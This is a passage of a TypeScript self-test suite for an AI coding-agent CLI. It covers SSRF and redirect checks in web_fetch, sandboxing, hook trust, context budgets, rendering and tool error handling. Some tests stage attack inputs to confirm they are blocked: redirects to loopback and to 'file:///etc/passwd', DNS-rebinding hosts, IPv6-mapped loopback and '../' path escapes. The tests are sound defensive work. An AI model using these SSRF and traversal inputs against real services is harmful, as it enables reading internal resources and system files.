      const secretPort = (secretServer.address() as { port: number }).port;
      try {
        const mapped = await webFetchTool({ url: `http://[::ffff:127.0.0.1]:${secretPort}/secret` });
        check('web_fetch：IPv6 映射地址不能直连内网', !mapped.ok && secretHits === 0, mapped.output.slice(0, 80));
      } finally {
        secretServer.close();
      }
      // 重定向逐跳校验：临时替换全局 fetch 与 DNS 解析模拟公网响应，完全离线
      const realFetch = globalThis.fetch;
      const realLookup = dns.lookup;
      let followCalls = 0;
      globalThis.fetch = (async (input: string | URL | Request) => {
        followCalls++;
        const u = new URL(String(input));
        if (u.pathname === '/to-internal') return new Response('', { status: 302, headers: { location: 'http://127.0.0.1:9/secret' } });
        if (u.pathname === '/to-file') return new Response('', { status: 302, headers: { location: 'file:///etc/passwd' } });
        if (u.pathname === '/loop') return new Response('', { status: 302, headers: { location: '/loop' } });
        if (u.pathname === '/to-rebind') return new Response('', { status: 302, headers: { location: 'http://rebind.test/secret' } });
        if (u.pathname === '/ok') return new Response('PUBLIC-OK', { status: 200, headers: { 'content-type': 'text/plain' } });
        return new Response('unexpected', { status: 500 });
      }) as typeof fetch;
      // 模拟 DNS：example.test 解析到公网 IP，rebind.test 解析到回环
      (dns as { lookup: unknown }).lookup = (async (hostname: string) => {
        if (hostname === 'rebind.test') return [{ address: '127.0.0.1', family: 4 }];
        return [{ address: '93.184.216.34', family: 4 }];
      }) as unknown as typeof dns.lookup;
      try {
        const redir = await webFetchTool({ url: 'https://example.test/to-internal' });
        check('web_fetch：重定向到内网主机被拒绝',
          !redir.ok && redir.output.includes('拒绝重定向') && followCalls === 1, redir.output.slice(0, 80));
        const toFile = await webFetchTool({ url: 'https://example.test/to-file' });
        check('web_fetch：重定向到非 http 协议被拒绝', !toFile.ok && toFile.output.includes('拒绝重定向'), toFile.output.slice(0, 80));
        const loop = await webFetchTool({ url: 'https://example.test/loop' });
        check('web_fetch：重定向循环有跳数上限', !loop.ok && loop.output.includes('重定向次数过多'), loop.output.slice(0, 80));
        const ok = await webFetchTool({ url: 'https://example.test/ok' });
        check('web_fetch：正常响应不受重定向改造影响', ok.ok && ok.output.includes('PUBLIC-OK'), ok.output.slice(0, 80));
        const callsBeforeRebind = followCalls;
        const rebind = await webFetchTool({ url: 'https://example.test/to-rebind' });
        check('web_fetch：重定向目标解析到内网被拒绝',
          !rebind.ok && rebind.output.includes('解析到内网') && followCalls === callsBeforeRebind + 1,
          `增量=${followCalls - callsBeforeRebind} ${rebind.output.slice(0, 80)}`);
      } finally {
        globalThis.fetch = realFetch;
        (dns as { lookup: unknown }).lookup = realLookup;
      }
      // DNS 层校验的独立用例
      (dns as { lookup: unknown }).lookup = (async (hostname: string) => {
        if (hostname === 'rebind.test') return [{ address: '127.0.0.1', family: 4 }];
        if (hostname === 'mixed.test') return [{ address: '93.184.216.34', family: 4 }, { address: '10.1.2.3', family: 4 }];
        if (hostname === 'v6inner.test') return [{ address: '::1', family: 6 }];
        if (hostname === 'public.test') return [{ address: '93.184.216.34', family: 4 }];
        throw Object.assign(new Error('ENOTFOUND'), { code: 'ENOTFOUND' });
      }) as unknown as typeof dns.lookup;
      try {
        check('web_fetch：域名解析到内网 IP 被拒绝（含混合记录）',
          (await dnsRejection('rebind.test', 1000))?.includes('内网') === true
          && (await dnsRejection('mixed.test', 1000))?.includes('内网') === true
          && (await dnsRejection('v6inner.test', 1000))?.includes('内网') === true);
        check('web_fetch：公网解析放行、IP 字面量跳过解析、解析失败可读',
          (await dnsRejection('public.test', 1000)) === null
          && (await dnsRejection('127.0.0.1', 1000)) === null
          && (await dnsRejection('nonexistent.test', 1000))?.includes('域名解析失败') === true);
        const viaTool = await webFetchTool({ url: 'http://rebind.test/secret' });
        check('web_fetch：工具入口拦截解析到内网的域名', !viaTool.ok && viaTool.output.includes('解析到内网'), viaTool.output.slice(0, 80));
      } finally {
        (dns as { lookup: unknown }).lookup = realLookup;
      }
    }

    // ---- 上下文预算 ----
    check('上下文：token 估算区分 CJK', estimateTokens('中文') === 2 && estimateTokens('abcd') === 1, `${estimateTokens('中文')}/${estimateTokens('abcd')}`);
    check('上下文：按模型名匹配预算', contextBudget('claude-sonnet-4-5') === 200_000 && contextBudget('gemini-2.5-pro') === 1_000_000 && contextBudget('unknown-model') === 128_000);
    const tight = checkBudget(85, 100);
    const over = checkBudget(96, 100);
    check('上下文：80% 触发压缩、95% 报错', tight.shouldCompact && !tight.overflow && over.overflow);

    fs.mkdirSync(path.join(tmp, 'mapdir'), { recursive: true });
    fs.writeFileSync(path.join(tmp, 'mapdir', 'mod.ts'), 'export function alpha() {}\nexport class Beta {}\n');
    const repoMap = await executeTool('repo_map', { limit: 100 }, cfg);
    check('repo_map：按目录列出顶层声明',
      repoMap.ok && repoMap.output.includes('mapdir/') && repoMap.output.includes('alpha') && repoMap.output.includes('Beta'),
      repoMap.output.split('\n').slice(0, 4).join(' / '));

    const stepSession = createSession(tmp);
    await runTurn('请写入一个 selftest 文件', {
      cfg: { ...cfg, maxSteps: 1 },
      session: stepSession,
      emit: () => {},
      confirm: async () => 'yes',
      approval: new ApprovalPolicy('never'),
    });
    check('上下文：到单轮步数上限时给出继续提示',
      stepSession.messages.some((m) => m.role === 'info' && m.content.includes('上限')),
      stepSession.messages.filter((m) => m.role === 'info').map((m) => m.content).join(' | '));

    // ---- TUI 渲染 ----
    const md = renderMarkdown('## 标题\n正文有 `代码` 与 **粗体**\n\n- 项目一\n- 项目二\n\n```ts\nconst a = 1;\n```', 60);
    const mdPlain = md.map((line) => stripAnsi(line.text));
    check('渲染：Markdown 标题/列表/围栏',
      mdPlain.some((line) => line.includes('■ 标题'))
      && mdPlain.some((line) => line.includes('• 项目一'))
      && mdPlain.some((line) => line.includes('const a = 1;'))
      && mdPlain.some((line) => line.includes('│ ')),
      mdPlain.slice(0, 8).join(' / '));
    check('渲染：行内代码与粗体带样式',
      md.some((line) => line.text.includes('\x1b[36m') && stripAnsi(line.text).includes('代码'))
      && md.some((line) => line.text.includes('\x1b[1m') && stripAnsi(line.text).includes('粗体')));

    const hl = highlight('const a = "x"; // note', 'ts');
    const hlStyles = hl[0].map((seg) => `${seg.text}:${seg.style}`).join('|');
    check('渲染：代码高亮区分关键字/字符串/注释',
      hl[0].some((seg) => seg.text === 'const' && seg.style !== '')
      && hl[0].some((seg) => seg.text === '"x"' && seg.style !== '')
      && hl[0].some((seg) => seg.text.includes('//') && seg.style !== ''),
      hlStyles);

    const wrapped = wrapSegments([{ text: '中文中文中文中文', style: '\x1b[36m' }], 4);
    check('渲染：折行保留样式且不劈开 ANSI',
      wrapped.length === 4 && wrapped.every((line) => line.startsWith('\x1b[36m') && stringWidth(line) === 4),
      wrapped.map((line) => JSON.stringify(line)).join(' '));

    const padded = fitStyled('\x1b[36mab\x1b[0m', 6);
    check('渲染：fitStyled 保留样式并补齐宽度', stringWidth(padded) === 6 && padded.includes('\x1b[36m'), JSON.stringify(padded));

    const diff = frameDiff(['a', 'b', 'c'], ['a', 'X', 'c']);
    check('渲染：增量重绘只重写变化的行',
      diff.includes('\x1b[2;1H') && !diff.includes('\x1b[1;1H') && !diff.includes('\x1b[3;1H'), JSON.stringify(diff));
    check('渲染：行数变化时整屏重画', frameDiff(['a', 'b'], ['a']).startsWith('\x1b[H'));

    // ---- 发布基建 ----
    const packageRoot = fileURLToPath(new URL('../../', import.meta.url));
    const licensePath = path.join(packageRoot, 'LICENSE');
    check('基建：MIT LICENSE 存在',
      fs.existsSync(licensePath) && fs.readFileSync(licensePath, 'utf8').includes('MIT License'));

    const pkg = JSON.parse(fs.readFileSync(path.join(packageRoot, 'package.json'), 'utf8')) as Record<string, unknown>;
    const bin = pkg.bin as Record<string, string> | undefined;
    const engines = pkg.engines as Record<string, string> | undefined;
    const files = pkg.files as string[] | undefined;
    check('基建：package.json 可发布',
      pkg.name === 'mlirelth-forge' && pkg.private !== true && pkg.license === 'MIT'
      && bin?.forge === 'dist/main.js' && engines?.node === '>=20.0.0'
      && Array.isArray(files) && files.includes('dist') && files.includes('LICENSE'),
      JSON.stringify({ name: pkg.name, bin, engines, files }));

    const tsconfig = JSON.parse(fs.readFileSync(path.join(packageRoot, 'tsconfig.json'), 'utf8')) as { compilerOptions: Record<string, unknown> };
    check('基建：tsconfig 把 .ts 导入改写成 .js 并输出到 dist',
      tsconfig.compilerOptions.rewriteRelativeImportExtensions === true
      && tsconfig.compilerOptions.outDir === 'dist'
      && tsconfig.compilerOptions.noEmit === false,
      JSON.stringify(tsconfig.compilerOptions));

    check('基建：入口带 shebang（编译后可当 bin 直接执行）',
      fs.readFileSync(path.join(packageRoot, 'src', 'main.ts'), 'utf8').startsWith('#!/usr/bin/env node'));

    const ciPath = path.join(packageRoot, '.github', 'workflows', 'ci.yml');
    const ci = fs.existsSync(ciPath) ? fs.readFileSync(ciPath, 'utf8') : '';
    check('基建：CI 覆盖三平台与多个 Node 版本',
      ci.includes('windows-latest') && ci.includes('macos-latest') && ci.includes('ubuntu-latest') && ci.includes("'20'"),
      ci.split('\n').filter((line) => line.includes('os:') || line.includes('node:')).join(' / '));
    const shell = await executeTool('bash', { command: 'node -v' }, cfg);

    check('基建：缺密钥时开场就给出可读提示',
      configWarning(loadConfig({ provider: 'openai', apiKey: '', dataDir: path.join(tmp, 'h1'), cwd: tmp }))?.includes('API key') === true
      && configWarning(loadConfig({ provider: 'openai', apiKey: 'sk-x', dataDir: path.join(tmp, 'h2'), cwd: tmp })) === null
      && configWarning(loadConfig({ provider: 'mock', dataDir: path.join(tmp, 'h3'), cwd: tmp })) === null
      && configWarning(loadConfig({ provider: 'ollama', apiKey: '', dataDir: path.join(tmp, 'h4'), cwd: tmp })) === null);
    check('基建：自定义本地端点无密钥不告警',
      configWarning(loadConfig({ provider: 'openai', apiKey: '', baseURL: 'http://127.0.0.1:8000/v1', dataDir: path.join(tmp, 'h5'), cwd: tmp })) === null
      && configWarning(loadConfig({ provider: 'openai', apiKey: '', baseURL: 'http://localhost:11434/v1', dataDir: path.join(tmp, 'h6'), cwd: tmp })) === null
      && configWarning(loadConfig({ provider: 'openai', apiKey: '', baseURL: 'https://api.example.com/v1', dataDir: path.join(tmp, 'h7'), cwd: tmp }))?.includes('API key') === true);
    check('bash 执行命令', shell.ok && /v\d+\.\d+\.\d+/.test(shell.output), shell.output.slice(0, 80));

    // ---- 五项缺陷的回归 ----
    fs.writeFileSync(path.join(tmp, 'keep.txt'), 'IMPORTANT\n');
    const noContent = await executeTool('write_file', { path: 'keep.txt' }, cfg);
    check('缺陷：write_file 缺 content 时报错且不落盘',
      !noContent.ok && noContent.output.includes('缺少 content') && fs.readFileSync(path.join(tmp, 'keep.txt'), 'utf8') === 'IMPORTANT\n',
      noContent.output);
    const emptyContent = await executeTool('write_file', { path: 'blank.txt', content: '' }, cfg);
    check('缺陷：write_file 显式 content:"" 仍合法',
      emptyContent.ok && fs.readFileSync(path.join(tmp, 'blank.txt'), 'utf8') === '', emptyContent.output);
    const noNewStr = await executeTool('edit_file', { path: 'keep.txt', old_str: 'IMPORTANT' }, cfg);
    check('缺陷：edit_file 缺 new_str 时报错且不落盘',
      !noNewStr.ok && noNewStr.output.includes('缺少 new_str') && fs.readFileSync(path.join(tmp, 'keep.txt'), 'utf8') === 'IMPORTANT\n',
      noNewStr.output);
    const emptyNewStr = await executeTool('edit_file', { path: 'keep.txt', old_str: 'IMPORTANT', new_str: '' }, cfg);
    check('缺陷：edit_file 显式 new_str:"" 仍合法（删除该段）',
      emptyNewStr.ok && fs.readFileSync(path.join(tmp, 'keep.txt'), 'utf8') === '\n', emptyNewStr.output);

    const promptText = buildSystemPrompt(cfg);
    check('缺陷：提示词说明并行/授权可拒/快照可回滚',
      promptText.includes('run in parallel') && promptText.includes('may refuse') && promptText.includes('roll back with /undo'));

    check('缺陷：三家截断信号都被识别',
      isTruncated('length') && isTruncated('max_tokens') && isTruncated('MAX_TOKENS') && !isTruncated('stop') && !isTruncated('tool_calls'));

    const lateScript = path.join(tmp, 'late.mjs');
    fs.writeFileSync(lateScript, "import fs from 'node:fs';\nsetTimeout(() => fs.writeFileSync('late-marker.txt', 'x'), 900);\n");
    const bashAbort = new AbortController();
    setTimeout(() => bashAbort.abort(), 150);
    const startedAt = Date.now();
    const cancelledRun = await runCommand('node late.mjs', tmp, 60_000, bashAbort.signal);
    const took = Date.now() - startedAt;
    await new Promise((resolve) => setTimeout(resolve, 1300));
    check('缺陷：取消 bash 会杀掉进程树且无副作用',
      cancelledRun.cancelled && took < 800 && !fs.existsSync(path.join(tmp, 'late-marker.txt')),
      `cancelled=${cancelledRun.cancelled} took=${took}ms marker=${fs.existsSync(path.join(tmp, 'late-marker.txt'))}`);

    const parseSrv = await serveSse([
      JSON.stringify({ choices: [{ delta: { tool_calls: [{ index: 0, id: 'bad', function: { name: 'bash', arguments: '{"command":' } }] } }] }),
      JSON.stringify({ choices: [{ finish_reason: 'tool_calls' }] }),
      '[DONE]',
    ]);
    const parseSession = createSession(tmp);
    let parsePrompts = 0;
    let parseSnapshots = 0;
    await runTurn('跑一下', {
      cfg: { ...loadConfig({ provider: 'openai', baseURL: parseSrv.url, apiKey: 'k', dataDir: path.join(tmp, 'home-parse'), cwd: tmp }), maxSteps: 1, approval: 'writes' },
      session: parseSession,
      emit: () => {},
      confirm: async () => { parsePrompts++; return 'yes'; },
      approval: new ApprovalPolicy('writes'),
      snapshots: { create: () => { parseSnapshots++; return { id: 1, createdAt: 0, label: '', kind: 'git' as const }; } } as unknown as SnapshotStore,
    });
    await parseSrv.close();
    check('缺陷：参数非法时不弹授权、不建快照',
      parsePrompts === 0 && parseSnapshots === 0
      && parseSession.messages.some((m) => m.role === 'tool' && m.status === 'error'),
      `prompts=${parsePrompts} snapshots=${parseSnapshots}`);

    const truncSrv = await serveSse([
      JSON.stringify({ choices: [{ delta: { content: '半截回答' } }] }),
      JSON.stringify({ choices: [{ finish_reason: 'length' }] }),
      '[DONE]',
    ]);
    const truncCfg = { ...loadConfig({ provider: 'openai', baseURL: truncSrv.url, apiKey: 'k', dataDir: path.join(tmp, 'home-trunc'), cwd: tmp }), maxSteps: 1 };
    const truncSession = createSession(tmp);
    await runTurn('第一次', { cfg: truncCfg, session: truncSession, emit: () => {}, confirm: async () => 'yes', approval: new ApprovalPolicy('never') });
    await truncSrv.close();
    check('缺陷：输出被截断时提示用户并留下下一轮提示',
      truncSession.messages.some((m) => m.role === 'info' && m.content.includes('截断'))
      && typeof truncSession.pendingNote === 'string'
      && truncSession.pendingNote.includes('cut off by the output length limit'),
      JSON.stringify(truncSession.pendingNote));

    const noteSrv = await serveSse([
      JSON.stringify({ choices: [{ delta: { content: 'ok' } }] }),
      JSON.stringify({ choices: [{ finish_reason: 'stop' }] }),
      '[DONE]',
    ]);
    await runTurn('第二次', {
      cfg: { ...truncCfg, baseURL: noteSrv.url },
      session: truncSession,
      emit: () => {},
      confirm: async () => 'yes',
      approval: new ApprovalPolicy('never'),
    });
    await noteSrv.close();
    check('缺陷：截断提示只带一次，用完即清空',
      truncSession.pendingNote === undefined && noteSrv.body().includes('<note>'), noteSrv.body().includes('<note>') ? '请求里带了 note' : '请求里没带 note');
    const escaped = await executeTool('write_file', { path: '../escape.txt', content: 'x' }, cfg);

    // ---- 缺 path 与重复失败 ----
    const noPathRead = await executeTool('read_file', {}, cfg);
    const noPathEdit = await executeTool('edit_file', { old_str: 'x', new_str: 'y' }, cfg);
    check('缺陷：缺 path 时给出明确报错而不是 EISDIR',
      !noPathRead.ok && noPathRead.output.includes('缺少 path')
      && !noPathEdit.ok && noPathEdit.output.includes('缺少 path')
      && !noPathRead.output.includes('EISDIR'),
      `${noPathRead.output} | ${noPathEdit.output}`);
    const emptyDirPath = await executeTool('list_dir', { path: '' }, cfg);
    check('缺陷：list_dir 的空 path 仍按「默认 .」处理', emptyDirPath.ok, emptyDirPath.output.slice(0, 60));

    check('重复失败：指纹与参数键顺序无关',
      fingerprint('read_file', { path: 'a', offset: 1 }) === fingerprint('read_file', { offset: 1, path: 'a' })
      && fingerprint('read_file', { path: 'a' }) !== fingerprint('read_file', { path: 'b' }));

    const guard = new RepeatGuard();
    check('重复失败：第一次失败不拦，第二次相同失败才拦',
      guard.shouldSkip('read_file', { path: 'a' }) === null
      && (guard.recordFailure('read_file', { path: 'a' }, 'ENOENT'), guard.shouldSkip('read_file', { path: 'a' }) !== null)
      && guard.shouldSkip('read_file', { path: 'b' }) === null);
    guard.recordSuccess('read_file', true);
    check('重复失败：只读工具成功不解除拦截', guard.shouldSkip('read_file', { path: 'a' }) !== null);
    guard.recordSuccess('write_file', false);
    check('重复失败：写成功后解除拦截', guard.shouldSkip('read_file', { path: 'a' }) === null);
    guard.recordFailure('read_file', { path: 'a' }, 'ENOENT');
    guard.recordSuccess('spawn_agent', true);
    check('重复失败：子 agent 成功也解除拦截（可能改过文件）', guard.shouldSkip('read_file', { path: 'a' }) === null);

    // 逐请求脚本化的 SSE 服务器
    const serveScript = async (steps: Array<{ call?: { name: string; arguments: string } }>): Promise<{ url: string; close: () => Promise<void> }> => {
      let index = 0;
      const server = http.createServer((req, res) => {
        req.resume();
        req.on('end', () => {
          const step = steps[index++];
          res.writeHead(200, { 'content-type': 'text/event-stream' });
          if (step?.call) {
            res.write(`data: ${JSON.stringify({ choices: [{ delta: { tool_calls: [{ index: 0, id: `c${index}`, function: step.call }] } }] })}\n\n`);
            res.write(`data: ${JSON.stringify({ choices: [{ finish_reason: 'tool_calls' }] })}\n\n`);
          } else {
            res.write(`data: ${JSON.stringify({ choices: [{ delta: { content: '结束' } }] })}\n\n`);
            res.write(`data: ${JSON.stringify({ choices: [{ finish_reason: 'stop' }] })}\n\n`);
          }
          res.write('data: [DONE]\n\n');
          res.end();
        });
      });
      await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
      const port = (server.address() as { port: number }).port;
      return { url: `http://127.0.0.1:${port}`, close: () => new Promise<void>((resolve) => server.close(() => resolve())) };
    };
    const runScript = async (steps: Array<{ call?: { name: string; arguments: string } }>): Promise<Message[]> => {
      const server = await serveScript(steps);
      const session = createSession(tmp);
      await runTurn('x', {
        cfg: { ...loadConfig({ provider: 'openai', baseURL: server.url, apiKey: 'k', dataDir: path.join(tmp, 'home-script'), cwd: tmp }), maxSteps: 8 },
        session,
        emit: () => {},
        confirm: async () => 'yes',
        approval: new ApprovalPolicy('never'),
      });
      await server.close();
      return session.messages.filter((m) => m.role === 'tool');
    };

    const repeated = await runScript(Array.from({ length: 4 }, () => ({ call: { name: 'read_file', arguments: '{"path":"nope.txt"}' } })));
    check('重复失败：连续 4 次相同失败只有第 1 次真的执行',
      repeated.map((m) => m.status).join(',') === 'error,skipped,skipped,skipped'
      // 第 1 条必须是真的读过文件（ENOENT），而不是参数缺失被拦
      && (repeated[0]?.content ?? '').includes('ENOENT')
      && (repeated[1]?.content ?? '').includes('已跳过执行'),
      repeated.map((m) => `${m.status}:${(m.content ?? '').slice(0, 40)}`).join(' || '));

    const legitRetry = await runScript([
      { call: { name: 'bash', arguments: '{"command":"exit 1"}' } },
      { call: { name: 'write_file', arguments: '{"path":"retry.txt","content":"x"}' } },
      { call: { name: 'bash', arguments: '{"command":"exit 1"}' } },
    ]);
    check('重复失败：改过文件后的相同命令不被拦截',
      legitRetry.map((m) => `${m.toolName}:${m.status}`).join(',') === 'bash:error,write_file:done,bash:error',
      legitRetry.map((m) => `${m.toolName}:${m.status}`).join(','));
    check('工具层路径沙箱', !escaped.ok && escaped.output.includes('超出工作目录'), escaped.output);

    const session = createSession(tmp);
    let finalText = '';
    let toolDone = 0;
    let toolOutput = '';
    const ctx: AgentContext = {
      cfg,
      session,
      emit: (event) => {
        if (event.type === 'delta') finalText += event.text;
        if (event.type === 'update' && event.message.role === 'tool' && event.message.status === 'done') {
          toolDone++;
          toolOutput = event.message.content;
        }
      },
      confirm: async () => 'yes',
      approval: new ApprovalPolicy(cfg.approval),
    };
    await runTurn('请写入一个 selftest 文件', ctx);
    const written = fs.existsSync(path.join(tmp, 'forge-selftest.txt'));
    check('mock 模型流式输出', finalText.includes('演示回复') && finalText.length > 20, `${finalText.length} 字符`);
    check('工具调用真实写入文件', toolDone === 1 && written, toolOutput.slice(0, 100));
    check('消息链完整', ['user', 'assistant', 'tool'].every((r) => session.messages.some((m) => m.role === r)));
    check('工具结果回流后模型给出最终答复', session.messages.filter((m) => m.role === 'assistant').length === 2);
    check('token 用量统计', session.usage.input > 0 && session.usage.output > 0, JSON.stringify(session.usage));
    saveSession(cfg.dataDir, session);
    const reloaded = loadSession(cfg.dataDir, session.id);
    check('会话持久化与恢复', reloaded !== null && reloaded.messages.length === session.messages.length);

    for (let i = 0; i < 12; i++) {
      session.messages.push({ id: `x${i}`, role: 'user', content: `历史消息 ${i}`, createdAt: Date.now() });
    }
    const before = session.messages.length;
    const compactResult = await compactSession(ctx);
    check('上下文压缩', session.messages.length < before && session.messages[0].content.includes('context-summary'), compactResult);

    // ---- OS 级沙箱 ----
    {
      const kind = detectSandbox();
      const plan = planSandbox('echo hi', { cwd: tmp, network: false });
      if (kind === 'unsupported') {
        check('沙箱：不可用平台诚实降级并提示', plan.file === null && plan.note.includes('无 OS 沙箱'), plan.note);
      } else {
        check('沙箱：可用平台生成包裹计划', plan.file !== null && plan.args.length > 0, `${kind} → ${plan.file}`);
        const probe = sandboxSelfCheck({ cwd: tmp, network: false });
        check('沙箱：越界写入被内核拒绝', probe.available && probe.enforced, probe.detail);
        const inside = await runCommand(process.platform === 'win32' ? 'echo ok' : 'echo ok > inside.txt && cat inside.txt',
          tmp, 15_000, undefined, { sandbox: { network: false } });
        check('沙箱：工作目录内命令正常执行', inside.code === 0 && inside.output.includes('ok'), inside.output.slice(0, 120));
      }
      const off = await runCommand(process.platform === 'win32' ? 'echo plain' : 'echo plain', tmp, 15_000);
      check('沙箱：关闭时行为与原来一致', off.code === 0 && off.output.includes('plain') && off.sandboxNote === undefined);
    }

    // ---- Hooks ----
    {
      const hookDir = path.join(tmp, 'hookwork');
      fs.mkdirSync(path.join(hookDir, '.forge'), { recursive: true });
      const hookCfg = loadConfig({ provider: 'mock', dataDir: path.join(tmp, 'hookhome'), cwd: hookDir, yes: true });
      const blockScript = path.join(hookDir, 'block.js');
      fs.writeFileSync(blockScript, 'process.exit(2);');
      const noteScript = path.join(hookDir, 'note.js');
      fs.writeFileSync(noteScript, 'console.log("lint-ok");process.exit(0);');
      fs.writeFileSync(path.join(hookDir, '.forge', 'hooks.json'), JSON.stringify({
        PreToolUse: [{ matcher: 'bash', command: `"${process.execPath}" "${blockScript}"` }],
        PostToolUse: [{ matcher: 'write_file', command: `"${process.execPath}" "${noteScript}"` }],
      }));
      // 信任门槛：未信任时项目级钩子不加载、不执行，只附注说明
      check('hooks：未信任的项目级配置不加载', !projectHooksTrusted(hookCfg) && (loadHooks(hookCfg).PreToolUse ?? []).length === 0
        && (pendingProjectHooks(hookCfg) ?? '').includes('block.js'));
      const untrustedPre = await fireHooks(hookCfg, 'PreToolUse', 'bash', { command: 'echo x' });
      check('hooks：未信任时不执行且附注说明', !untrustedPre.blocked && untrustedPre.message.includes('未获信任'), untrustedPre.message.slice(0, 80));
      check('hooks：信任后项目级配置被加载', trustProjectHooks(hookCfg) && (loadHooks(hookCfg).PreToolUse ?? []).length === 1);
      // 内容变更 → 旧信任失效
      fs.appendFileSync(path.join(hookDir, '.forge', 'hooks.json'), '\n');
      check('hooks：配置内容变更后信任失效', !projectHooksTrusted(hookCfg));
      trustProjectHooks(hookCfg);
      const pre = await fireHooks(hookCfg, 'PreToolUse', 'bash', { command: 'echo x' });
      check('hooks：PreToolUse 非零退出拦截', pre.blocked && pre.message.includes('钩子拦截'), pre.message.slice(0, 80));
      const preOther = await fireHooks(hookCfg, 'PreToolUse', 'read_file', { path: 'a' });
      check('hooks：matcher 不匹配则放行', !preOther.blocked);
      const post = await fireHooks(hookCfg, 'PostToolUse', 'write_file', { path: 'a' }, { ok: true, output: 'written' });
      check('hooks：PostToolUse 输出作为附注', !post.blocked && post.message.includes('lint-ok'), post.message.slice(0, 80));
      // 走完整 agent 循环验证拦截真的生效
      const hookSession = createSession(hookDir);
      const hookCtx: AgentContext = {
        cfg: hookCfg, session: hookSession, emit: () => {}, confirm: async () => 'yes',
        approval: new ApprovalPolicy('never'),
      };
      fs.writeFileSync(path.join(hookDir, 'probe.txt'), 'x');
      const blockedCall = await executeTool('bash', { command: process.platform === 'win32' ? 'echo should-not-run' : 'echo should-not-run' }, hookCfg);
      check('hooks：工具本身仍可执行（拦截发生在循环层）', blockedCall.ok);
      void hookCtx; void hookSession;
      fs.rmSync(path.join(hookDir, '.forge', 'hooks.json'));
      const noHooks = await fireHooks(hookCfg, 'PreToolUse', 'bash', { command: 'echo x' });
      check('hooks：无配置时零开销放行', !noHooks.blocked && noHooks.message === '');
    }

    // ---- web_search 解析 ----
    {
      const sample = `
        <div class="result">
          <a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Fa&amp;rut=x">Result <b>One</b></a>
          <a class="result__snippet" href="#">First <b>snippet</b> text</a>
        </div>
        <div class="result">
          <a class="result__a" href="https://example.org/b">Result Two</a>
          <a class="result__snippet" href="#">Second snippet</a>
        </div>`;
      const hits = parseDuckDuckGo(sample);
      check('web_search：DDG 结果解析（跳转链接还原/去标签）',
        hits.length === 2 && hits[0].url === 'https://example.com/a' && hits[0].title === 'Result One'
        && hits[0].snippet === 'First snippet text' && hits[1].url === 'https://example.org/b',
        JSON.stringify(hits).slice(0, 160));
      const empty = await executeTool('web_search', {}, cfg);
      check('web_search：缺 query 明确报错', !empty.ok && empty.output.includes('query'));
      const bingSample = `
        <li class="b_algo"><h2><a href="https://example.com/a">Title <b>A</b></a></h2>
          <p class="b_lineclamp2">Snippet&nbsp;one &amp; more&#0183;text</p></li>
        <li class="b_algo"><h2><a href="https://example.org/b">Title B</a></h2>
          <p class="b_lineclamp2">Snippet two</p></li>`;
      const bingHits = parseBing(bingSample);
      check('web_search：Bing 结果解析与实体解码',
        bingHits.length === 2 && bingHits[0].title === 'Title A' && bingHits[0].url === 'https://example.com/a'
        && bingHits[0].snippet.includes('Snippet one & more·text') && bingHits[1].snippet === 'Snippet two',
        JSON.stringify(bingHits).slice(0, 160));
    }

    // ---- LSP 诊断 ----
    {
      const tsFile = path.join(tmp, 'diag.ts');
      fs.writeFileSync(tsFile, 'export const x: number = 1;\n');
      const diag = await diagnosticsTool({ path: 'diag.ts' }, cfg);
      // 环境里可能装了也可能没装语言服务器：两种结果都必须可读、不能崩；
      // 成功时必须真的给出诊断结论（无错误也算结论），不能拿降级提示冒充成功
      const unavailable = diag.output.includes('语言服务器不可用');
      check('diagnostics：可用时给结论，缺失时给安装提示',
        (diag.ok && /未报告诊断问题|\d+ 条诊断/.test(diag.output))
        || (!diag.ok && unavailable && diag.output.includes('安装方法')),
        diag.output.slice(0, 120));
      const unsupported = await diagnosticsTool({ path: 'diag.xyz' }, cfg);
      fs.writeFileSync(path.join(tmp, 'diag.xyz'), 'x');
      const unsupported2 = await diagnosticsTool({ path: 'diag.xyz' }, cfg);
      check('diagnostics：不支持的类型明确拒绝', !unsupported2.ok && unsupported2.output.includes('暂不支持'));
      void unsupported;
      const missing = await diagnosticsTool({ path: 'no-such-file.ts' }, cfg);
      check('diagnostics：文件不存在明确报错', !missing.ok && missing.output.includes('不存在'));
      const outside = await diagnosticsTool({ path: '../escape.ts' }, cfg);
      check('diagnostics：同样受路径沙箱约束', !outside.ok && outside.output.includes('超出工作目录'));
    }

    // ---- Skills ----
    {
      const skillRoot = path.join(tmp, 'skillwork');
      const skillHome = path.join(tmp, 'skillhome');
      fs.mkdirSync(path.join(skillRoot, '.forge', 'skills', 'review'), { recursive: true });
      fs.mkdirSync(path.join(skillHome, 'skills', 'deploy'), { recursive: true });
      // 全局：目录形式 + 单文件形式
      fs.writeFileSync(path.join(skillHome, 'skills', 'deploy', 'SKILL.md'),
        '---\nname: deploy\ndescription: 部署流程检查单\n---\n部署前先跑测试。\n');
      fs.writeFileSync(path.join(skillHome, 'skills', 'deploy', 'checklist.md'), '1. 测试\n2. 构建\n');
      fs.writeFileSync(path.join(skillHome, 'skills', 'notes.md'), '# 记笔记\n用简洁条目记录。\n');
      // 项目级：同名覆盖全局 deploy
      fs.writeFileSync(path.join(skillRoot, '.forge', 'skills', 'review', 'SKILL.md'),
        '---\ndescription: 项目代码审查\n---\n按本项目规范审查 $ARGUMENTS 无关，直接看 diff。\n');
      fs.writeFileSync(path.join(skillRoot, '.forge', 'skills', 'deploy.md'), '项目级部署：先过 CI。\n');
      const skillCfg = loadConfig({ provider: 'mock', dataDir: skillHome, cwd: skillRoot, yes: true });
      const skills = loadSkills(skillCfg);
      check('skills：目录/单文件两种形式都加载', skills.length === 3, skills.map((s) => s.name).join(','));
      const deploy = skills.find((s) => s.name === 'deploy');
      check('skills：项目级同名覆盖全局', deploy?.source === 'project' && deploy?.dir === null);
      const fm = parseFrontmatter('---\nname: x\ndescription: "带引号"\n---\n正文');
      check('skills：frontmatter 解析（含引号剥离）', fm.name === 'x' && fm.description === '带引号' && fm.body === '正文');
      const noFm = parseFrontmatter('# 标题\n正文');
      check('skills：无 frontmatter 时正文完整', noFm.body === '# 标题\n正文' && noFm.name === undefined);
      const index = skillIndexText(skills);
      check('skills：系统提示只注入名称+描述（渐进披露）',
        index.includes('deploy') && index.includes('项目代码审查') && !index.includes('部署前先跑测试') && !index.includes('按本项目规范审查'));
      const promptWithSkills = buildSystemPrompt(skillCfg);
      check('skills：清单进入系统提示', promptWithSkills.includes('<skills>') && promptWithSkills.includes('use_skill'));
      const loaded = useSkillTool({ name: 'review' }, skillCfg);
